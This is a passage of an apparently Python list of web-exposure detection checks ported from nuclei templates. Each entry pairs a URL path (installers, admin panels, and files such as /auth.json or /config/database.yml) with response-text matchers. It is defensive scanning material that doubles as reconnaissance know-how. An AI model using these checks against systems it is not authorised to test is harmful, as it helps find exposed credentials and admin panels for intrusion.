        "severity": 'high', "path": '/_profiler/empty/search/results?limit=10',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Symfony Profiler - Detect (ported from nuclei template http/exposures/configs/symfony-profiler.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Symfony Profiler', '<title>Profiler</title>', 'Symfony-Debug-Toolbar'], 'condition': 'or'}],
    },
    {
        "id": 'service-pwd', "name": 'service.pwd - Sensitive Information Disclosure',
        "severity": 'high', "path": '/_vti_pvt/service.pwd',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'service.pwd - Sensitive Information Disclosure (ported from nuclei template http/misconfiguration/service-pwd.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['# -FrontPage-'], 'condition': 'or'}],
    },
    {
        "id": 'secnet-info-leak', "name": 'Secnet Intelligent Routing System actpt_5g.data - Information Leak',
        "severity": 'high', "path": '/actpt_5g.data',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Secnet Intelligent Routing System actpt_5g.data - Information Leak (ported from nuclei template http/misconfiguration/secnet-info-leak.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"http_username":', '"http_passwd":'], 'condition': 'or'}],
    },
    {
        "id": 'administrate-dashboard', "name": 'Administrate Dashboard Exposure',
        "severity": 'high', "path": '/admin',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Administrate Dashboard Exposure (ported from nuclei template http/misconfiguration/administrate-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Search Customers', 'Administrate', 'New customer</a>'], 'condition': 'or'}],
    },
    {
        "id": 'unauthenticated-airflow-instance', "name": 'Unauthenticated Airflow Instance',
        "severity": 'high', "path": '/admin/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Unauthenticated Airflow Instance (ported from nuclei template http/misconfiguration/airflow/unauthenticated-airflow.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Airflow - DAGs</title>'], 'condition': 'or'}],
    },
    {
        "id": 'poste-io-installer', "name": 'Poste.io - Installer',
        "severity": 'high', "path": '/admin/install/server',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Poste.io - Installer (ported from nuclei template http/misconfiguration/installer/poste-io-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Initial server configuration', 'poste'], 'condition': 'or'}],
    },
    {
        "id": 'filestash-admin-config', "name": 'Filestash Admin Password Configuration',
        "severity": 'high', "path": '/admin/setup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Filestash Admin Password Configuration (ported from nuclei template http/exposures/configs/filestash-admin-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Admin Console</title>', 'component-loader'], 'condition': 'or'}],
    },
    {
        "id": 'fusionauth-admin-setup', "name": 'FusionAuth Exposed Admin Setup',
        "severity": 'high', "path": '/admin/setup-wizard',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'FusionAuth Exposed Admin Setup (ported from nuclei template http/misconfiguration/fusionauth-admin-setup.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>FusionAuth Setup Wizard', 'FusionAuth is now installed and running'], 'condition': 'or'}],
    },
    {
        "id": 'ruckus-unleashed-install', "name": 'Ruckus Unleashed Exposed Installation',
        "severity": 'high', "path": '/admin/wizard.jsp',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ruckus Unleashed Exposed Installation (ported from nuclei template http/misconfiguration/installer/ruckus-unleashed-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Setup Wizard', '/ruckus'], 'condition': 'or'}],
    },
    {
        "id": 'symfony-debug', "name": 'Symfony Debug Mode',
        "severity": 'high', "path": '/admin_dev.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Symfony Debug Mode (ported from nuclei template http/misconfiguration/symfony/symfony-debug.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['x-debug-token-link:', '/_profiler/', 'debug mode</a> is enabled.', 'id="sfWebDebugSymfony"'], 'condition': 'or'}],
    },
    {
        "id": 'ruckus-smartzone-install', "name": 'Ruckus SmartZone Exposed Installation',
        "severity": 'high', "path": '/adminweb/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ruckus SmartZone Exposed Installation (ported from nuclei template http/misconfiguration/installer/ruckus-smartzone-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Welcome to the Ruckus', 'Setup Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'mlflow-unauth', "name": 'Mlflow - Unauthenticated Access',
        "severity": 'high', "path": '/ajax-api/2.0/preview/mlflow/experiments/get?experiment_id=0',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Mlflow - Unauthenticated Access (ported from nuclei template http/misconfiguration/mlflow-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['experiment_id', 'artifact_location'], 'condition': 'or'}],
    },
    {
        "id": 'phalcon-framework-source', "name": 'Phalcon Framework - Source Code Leakage',
        "severity": 'high', "path": '/anything_here',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Phalcon Framework - Source Code Leakage (ported from nuclei template http/exposures/configs/phalcon-framework-source.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Phalcon Framework', 'AnythingHereController'], 'condition': 'or'}],
    },
    {
        "id": 'apache-zeppelin-unauth', "name": 'Apache Zeppelin - Unauthenticated Access',
        "severity": 'high', "path": '/api/security/ticket',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache Zeppelin - Unauthenticated Access (ported from nuclei template http/misconfiguration/apache/apache-zeppelin-unauth.yaml)',
        # The anonymous ticket is the actual evidence of unauthenticated access.
        # Pairing it with a bare status":"OK made any API that answers
        # {"status":"ok"} look like an exposed Zeppelin.
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"ticket":"anonymous"'], 'condition': 'or'}],
    },
    {
        "id": 'saltbo-zpan-installer', "name": 'Saltbo/zpan Installer - Exposure',
        "severity": 'high', "path": '/api/system/options/core.email',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Saltbo/zpan Installer - Exposure (ported from nuclei template http/misconfiguration/installer/saltbo-zpan-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>ZPan', 'system is not initialized'], 'condition': 'or'}],
    },
    {
        "id": 'photoprism-unauth-exposure', "name": 'PhotoPrism - Unauthenticated Exposure',
        "severity": 'high', "path": '/api/v1/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'PhotoPrism - Unauthenticated Exposure (ported from nuclei template http/misconfiguration/photoprism-unauth-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PhotoPrism'], 'condition': 'or'}],
    },
    {
        "id": 'magento-config-disclosure', "name": 'Magento Configuration Panel - Detect',
        "severity": 'high', "path": '/app/etc/local.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Magento Configuration Panel - Detect (ported from nuclei template http/exposures/configs/magento-config-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['* Magento', '<dbname>'], 'condition': 'or'}],
    },
    {
        "id": 'wazuh-default-login', "name": 'Wazuh - Default Login',
        "severity": 'high', "path": '/app/login',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Wazuh - Default Login (ported from nuclei template http/default-logins/wazuh-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"username":', '"roles":'], 'condition': 'or'}],
    },
    {
        "id": 'hikvision-env', "name": 'Hikvision Springboot Env Actuator - Detect',
        "severity": 'high', "path": '/artemis/env',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Hikvision Springboot Env Actuator - Detect (ported from nuclei template http/misconfiguration/hikvision-env.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['applicationConfig', 'activeProfiles', 'server.port', 'local.server.port', 'application/vnd.spring-boot.actuator', 'application/vnd.spring-boot.actuator.v1+json', 'application/vnd.spring-boot.actuator.v2+json', 'application/vnd.spring-boot.actuator.v3+json'], 'condition': 'or'}],
    },
    {
        "id": 'artifactory-anonymous-deploy', "name": 'Artifactory anonymous deploy',
        "severity": 'high', "path": '/artifactory/ui/repodata?deploy=true',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Artifactory anonymous deploy (ported from nuclei template http/misconfiguration/artifactory-anonymous-deploy.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"repoKey"'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-terminal-exposure', "name": 'Laravel Terminal - Exposed',
        "severity": 'high', "path": '/asf/terminal',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Terminal - Exposed (ported from nuclei template http/misconfiguration/laravel-terminal-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Laravel Terminal', 'terminal.endpoint'], 'condition': 'or'}],
    },
    {
        "id": 'auth-json', "name": 'Auth.json File - Disclosure',
        "severity": 'high', "path": '/auth.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Auth.json File - Disclosure (ported from nuclei template http/exposures/files/auth-json.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"http-basic": {', '"username":', '"password":', '"github-oauth": {', '"github.com":', '"bitbucket-oauth":', '"consumer-key":', '"consumer-secret":'], 'condition': 'or'}],
    },
    {
        "id": 'call-com-installer', "name": 'Call.com Setup Page - Exposure',
        "severity": 'high', "path": '/auth/setup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Call.com Setup Page - Exposure (ported from nuclei template http/misconfiguration/installer/call-com-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Setup | Cal.com', 'Minimum 15 characters long</li>'], 'condition': 'or'}],
    },
    {
        "id": 'socks5-vpn-config', "name": 'Socks5 VPN - Sensitive File Disclosure',
        "severity": 'high', "path": '/backup/config.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Socks5 VPN - Sensitive File Disclosure (ported from nuclei template http/exposures/files/socks5-vpn-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<config>', 'password=', 'username='], 'condition': 'or'}],
    },
    {
        "id": 'avaya-phone-default-login', "name": 'Avaya Phone Web Interface - Default Login',
        "severity": 'high', "path": '/cgi-bin/J100WebServer.cgi?Operation=0',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Avaya Phone Web Interface - Default Login (ported from nuclei template http/default-logins/avaya-phone-default-login.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['/cgi-bin/J100WebServer.cgi?Operation=211', 'id=\\', 'Invalid username or password'], 'condition': 'or'}],
    },
    {
        "id": 'unauth-ckfinder', "name": 'CKFinder - Unauthenticated Exposure',
        "severity": 'high', "path": '/ckfinder/ckfinder.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'CKFinder - Unauthenticated Exposure (ported from nuclei template http/misconfiguration/unauth-ckfinder.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>CKFinder</title>', 'CKFinderFrameWindow', 'var ckfinder = new CKFinder', 'CKFinder.start()'], 'condition': 'or'}],
    },
    {
        "id": 'deos-openview-panel', "name": 'DEOS OPENview Admin Panel Unauthenticated Access',
        "severity": 'high', "path": '/client/index.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'DEOS OPENview Admin Panel Unauthenticated Access (ported from nuclei template http/misconfiguration/deos-openview-admin.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>OPENview</title>'], 'condition': 'or'}],
    },
    {
        "id": 'collibra-properties', "name": 'Collibra Properties Exposure',
        "severity": 'high', "path": '/collibra.properties',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Collibra Properties Exposure (ported from nuclei template http/exposures/configs/collibra-properties.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['collibra.url', 'collibra.port', 'collibra.user', 'collibra.password', 'bytes'], 'condition': 'or'}],
    },
    {
        "id": 'prometheus-unauth', "name": 'Prometheus Monitoring System - Unauthenticated',
        "severity": 'high', "path": '/config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Prometheus Monitoring System - Unauthenticated (ported from nuclei template http/misconfiguration/prometheus/prometheus-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['global:', 'scrape_configs:', 'scrape_interval'], 'condition': 'or'}],
    },
    {
        "id": 'unauthenticated-zipkin', "name": 'Zipkin Discovery',
        "severity": 'high', "path": '/config.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Zipkin Discovery (ported from nuclei template http/misconfiguration/unauthenticated-zipkin.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['environment', 'defaultLookback'], 'condition': 'or'}],
    },
    {
        "id": 'config-properties', "name": 'Config Properties Exposure',
        "severity": 'high', "path": '/config.properties',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Config Properties Exposure (ported from nuclei template http/exposures/configs/config-properties.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['bytes'], 'condition': 'or'}],
    },
    {
        "id": 'rails-database-config', "name": 'Ruby on Rails Database Configuration File - Detect',
        "severity": 'high', "path": '/config/database.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ruby on Rails Database Configuration File - Detect (ported from nuclei template http/exposures/configs/rails-database-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['adapter:', 'database:', 'production:'], 'condition': 'or'}],
    },
    {
        "id": 'symfony-database-config', "name": 'Symfony Database Configuration File - Detect',
        "severity": 'high', "path": '/config/databases.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Symfony Database Configuration File - Detect (ported from nuclei template http/exposures/configs/symfony-database-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['class:', 'param:'], 'condition': 'or'}],
    },
    {
        "id": 'sphinxsearch-config', "name": 'Sphinx Search Config - Exposure',
        "severity": 'high', "path": '/config/development.sphinx.conf',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Sphinx Search Config - Exposure (ported from nuclei template http/exposures/configs/sphinxsearch-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['sql_user', 'sql_pass', 'indexer'], 'condition': 'or'}],
    },
    {
        "id": 'pcoweb-unauth', "name": 'pCOWeb - Unauth',
        "severity": 'high', "path": '/config/pw_left_bar.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'pCOWeb - Unauth (ported from nuclei template http/misconfiguration/pcoweb-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['System is using', 'pCOWeb', 'Configuration'], 'condition': 'or'}],
    },
    {
        "id": 'redmine-config', "name": 'Redmine Configuration File - Detect',
        "severity": 'high', "path": '/configuration.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Redmine Configuration File - Detect (ported from nuclei template http/exposures/files/redmine-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['user_name', 'Redmine'], 'condition': 'or'}],
    },
    {
        "id": 'jackett-installer', "name": 'Jackett - Installer',
        "severity": 'high', "path": '/configure',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jackett - Installer (ported from nuclei template http/misconfiguration/installer/jackett-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Jackett', 'Install</a>'], 'condition': 'or'}],
    },
    {
        "id": 'aem-explorer-nodetypes', "name": 'Adobe AEM Explorer NodeTypes Exposure',
        "severity": 'high', "path": '/crx/explorer/nodetypes/index.jsp',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Adobe AEM Explorer NodeTypes Exposure (ported from nuclei template http/misconfiguration/aem/aem-explorer-nodetypes.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['nodetypeadmin', 'Registered Node Types'], 'condition': 'or'}],
    },
    {
        "id": 'darkstat-detect', "name": 'Detect Darkstat Reports',
        "severity": 'high', "path": '/darkstat/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Darkstat Reports (ported from nuclei template http/exposures/logs/darkstat-detect.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['darkstat', '<title>Graphs', 'Measuring for', 'hosts</a>'], 'condition': 'or'}],
    },
    {
        "id": 'robomongo-credential', "name": 'RoboMongo Credential - Exposure',
        "severity": 'high', "path": '/db/robomongo.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'RoboMongo Credential - Exposure (ported from nuclei template http/exposures/configs/robomongo-credential.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['databaseName', 'userPassword', 'serverHost'], 'condition': 'or'}],
    },
    {
        "id": 'openbmcs-secret-disclosure', "name": 'OpenBMCS 2.4 - Information Disclosure',
        "severity": 'high', "path": '/debug/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OpenBMCS 2.4 - Information Disclosure (ported from nuclei template http/misconfiguration/openbmcs/openbmcs-secret-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['change_password_sqls', 'Index of /debug'], 'condition': 'or'}],
    },
    {
        "id": 'sftp-deployment-config', "name": 'Atom SFTP Configuration File - Detect',
        "severity": 'high', "path": '/deployment-config.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Atom SFTP Configuration File - Detect (ported from nuclei template http/exposures/configs/sftp-deployment-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"host":', '"username":', '"password":', '"remotePath":'], 'condition': 'or'}],
    },
    {
        "id": 'druid-monitor', "name": 'Alibaba Druid Monitor Unauthorized Access',
        "severity": 'high', "path": '/druid/index.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Alibaba Druid Monitor Unauthorized Access (ported from nuclei template http/misconfiguration/druid-monitor.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Druid Stat Index</title>'], 'condition': 'or'}],
    },
    {
        "id": 'spip-install', "name": 'SPIP Install - Exposure',
        "severity": 'high', "path": '/ecrire/?exec=install',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SPIP Install - Exposure (ported from nuclei template http/misconfiguration/installer/spip-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Installing publication system...', 'SPIP'], 'condition': 'or'}],
    },
    {
        "id": 'elmah-log-file', "name": 'ELMAH Exposure',
        "severity": 'high', "path": '/elmah',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'ELMAH Exposure (ported from nuclei template http/exposures/logs/elmah-log-file.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Error Log for'], 'condition': 'or'}],
    },
    {
        "id": 'ftp-credentials-exposure', "name": 'FTP Credentials Exposure',
        "severity": 'high', "path": '/ftpsync.settings',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'FTP Credentials Exposure (ported from nuclei template http/exposures/configs/ftp-credentials-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['FTPSync', 'overwrite_newer_prevention', 'default_folder_permissions'], 'condition': 'or'}],
    },
    {
        "id": 'gocd-cruise-configuration', "name": 'GoCd Cruise Configuration disclosure',
        "severity": 'high', "path": '/go/add-on/business-continuity/api/cruise_config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'GoCd Cruise Configuration disclosure (ported from nuclei template http/misconfiguration/gocd/gocd-cruise-configuration.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['server agentAutoRegisterKey', 'webhookSecret', 'tokenGenerationKey'], 'condition': 'or'}],
    },
    {
        "id": 'unauth-axyom-network-manager', "name": 'Unauthenticated Axyom Network Manager',
        "severity": 'high', "path": '/home',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Unauthenticated Axyom Network Manager (ported from nuclei template http/misconfiguration/unauth-axyom-network-manager.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Axyom Network Manager'], 'condition': 'or'}],
    },
    {
        "id": 'freshrss-unauth', "name": 'Freshrss Admin Dashboard - Exposed',
        "severity": 'high', "path": '/i/?a=logs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Freshrss Admin Dashboard - Exposed (ported from nuclei template http/misconfiguration/freshrss-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['a=logout', 'FreshRSS', 'c=user&amp;a=profile'], 'condition': 'or'}],
    },
    {
        "id": 'freshrss-installer', "name": 'FreshRSS - Installation',
        "severity": 'high', "path": '/i/?rid',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'FreshRSS - Installation (ported from nuclei template http/misconfiguration/installer/freshrss-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Installation · FreshRSS'], 'condition': 'or'}],
    },
    {
        "id": 'icinga-installer', "name": 'Icinga Web 2 Installer Exposure',
        "severity": 'high', "path": '/icingaweb2/setup',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Icinga Web 2 Installer Exposure (ported from nuclei template http/misconfiguration/installer/icinga-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Welcome to the configuration of Icinga Web 2', 'Setup Token'], 'condition': 'or'}],
    },
    {
        "id": 'concrete-installer', "name": 'Concrete Installer',
        "severity": 'high', "path": '/index.php/install',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Concrete Installer (ported from nuclei template http/misconfiguration/installer/concrete-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['install concrete', 'choose language'], 'condition': 'or'}],
    },
    {
        "id": 'magento-installer', "name": 'Magento Installation Wizard',
        "severity": 'high', "path": '/index.php/install/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Magento Installation Wizard (ported from nuclei template http/misconfiguration/installer/magento-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Magento Installation Wizard', "Welcome to Magento's Installation Wizard!"], 'condition': 'or'}],
    },
    {
        "id": 'testrail-install', "name": 'TestRail Installation Wizard',
        "severity": 'high', "path": '/index.php?/installer',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'TestRail Installation Wizard (ported from nuclei template http/misconfiguration/installer/testrail-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['TestRail Installation Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'phpipam-installer', "name": 'PHP IPAM Installation Page - Exposed',
        "severity": 'high', "path": '/index.php?page=install',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'PHP IPAM Installation Page - Exposed (ported from nuclei template http/misconfiguration/installer/phpipam-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>phpipam installation</title>'], 'condition': 'or'}],
    },
    {
        "id": 'freescout-installer', "name": 'FreeScout Installer Exposure',
        "severity": 'high', "path": '/install',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'FreeScout Installer Exposure (ported from nuclei template http/misconfiguration/installer/freescout-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['FreeScout Installer', 'Easy Installation and Setup Wizard'], 'condition': 'or'}],
    },
    {
        "id": 'adguard-installer', "name": 'AdGuard - Installation',
        "severity": 'high', "path": '/install.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AdGuard - Installation (ported from nuclei template http/misconfiguration/installer/adguard-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Setup AdGuard Home'], 'condition': 'or'}],
    },
    {
        "id": 'emlog-installer', "name": 'Emlog Pro - Installation',
        "severity": 'high', "path": '/install.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Emlog Pro - Installation (ported from nuclei template http/misconfiguration/installer/emlog-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['>MySQL', 'install.php?action=install', 'emlog'], 'condition': 'or'}],
    },
    {
        "id": 'drupal-install', "name": 'Drupal Install',
        "severity": 'high', "path": '/install.php?profile=default',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Drupal Install (ported from nuclei template http/misconfiguration/installer/drupal-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Choose language | Drupal</title>'], 'condition': 'or'}],
    },
    {
        "id": 'tasmota-install', "name": 'Tasmota Installer Exposure',
        "severity": 'high', "path": '/install/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Tasmota Installer Exposure (ported from nuclei template http/misconfiguration/installer/tasmota-install.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Install Tasmota', 'Tasmota Installer'], 'condition': 'or'}],
    },
    {
        "id": 'phpbb-installer', "name": 'phpBB Installation File Exposure',
        "severity": 'high', "path": '/install/app.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'phpBB Installation File Exposure (ported from nuclei template http/misconfiguration/installer/phpbb-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Installation Panel', 'Introduction'], 'condition': 'or'}],
    },
    {
        "id": 'librenms-installer', "name": 'LibreNMS Installation Page - Exposure',
        "severity": 'high', "path": '/install/checks',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'LibreNMS Installation Page - Exposure (ported from nuclei template http/misconfiguration/installer/librenms-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['LibreNMS Install'], 'condition': 'or'}],
    },
    {
        "id": 'strongshop-installer', "name": 'StrongShop Installer - Exposure',
        "severity": 'high', "path": '/install/index.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'StrongShop Installer - Exposure (ported from nuclei template http/misconfiguration/installer/strongshop-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['StrongShop', 'id="install'], 'condition': 'or'}],
    },
    {
        "id": 'eyoucms-installer', "name": 'EyouCMS - Installation',
        "severity": 'high', "path": '/install/index.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'EyouCMS - Installation (ported from nuclei template http/misconfiguration/installer/eyoucms-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['EyouCms', '/install/index.php?step=2', '使用协议</p>'], 'condition': 'or'}],
    },
    {
        "id": 'easy-wi-installer', "name": 'Easy-WI Installation Page - Exposure',
        "severity": 'high', "path": '/install/install.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Easy-WI Installation Page - Exposure (ported from nuclei template http/misconfiguration/installer/easy-wi-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Welcome to the Easy-WI installer!'], 'condition': 'or'}],
    },
    {
        "id": 'growi-installer', "name": 'GROWI Installer - Exposure',
        "severity": 'high', "path": '/installer',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'GROWI Installer - Exposure (ported from nuclei template http/misconfiguration/installer/growi-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Installer - GROWI</title>'], 'condition': 'or'}],
    },
    {
        "id": 'orangehrm-installer', "name": 'OrangeHrm Installer',
        "severity": 'high', "path": '/installer/installerUI.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OrangeHrm Installer (ported from nuclei template http/misconfiguration/installer/orangehrm-installer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['OrangeHRM Web Installation Wizard', 'admin user creation'], 'condition': 'or'}],
    },
    {
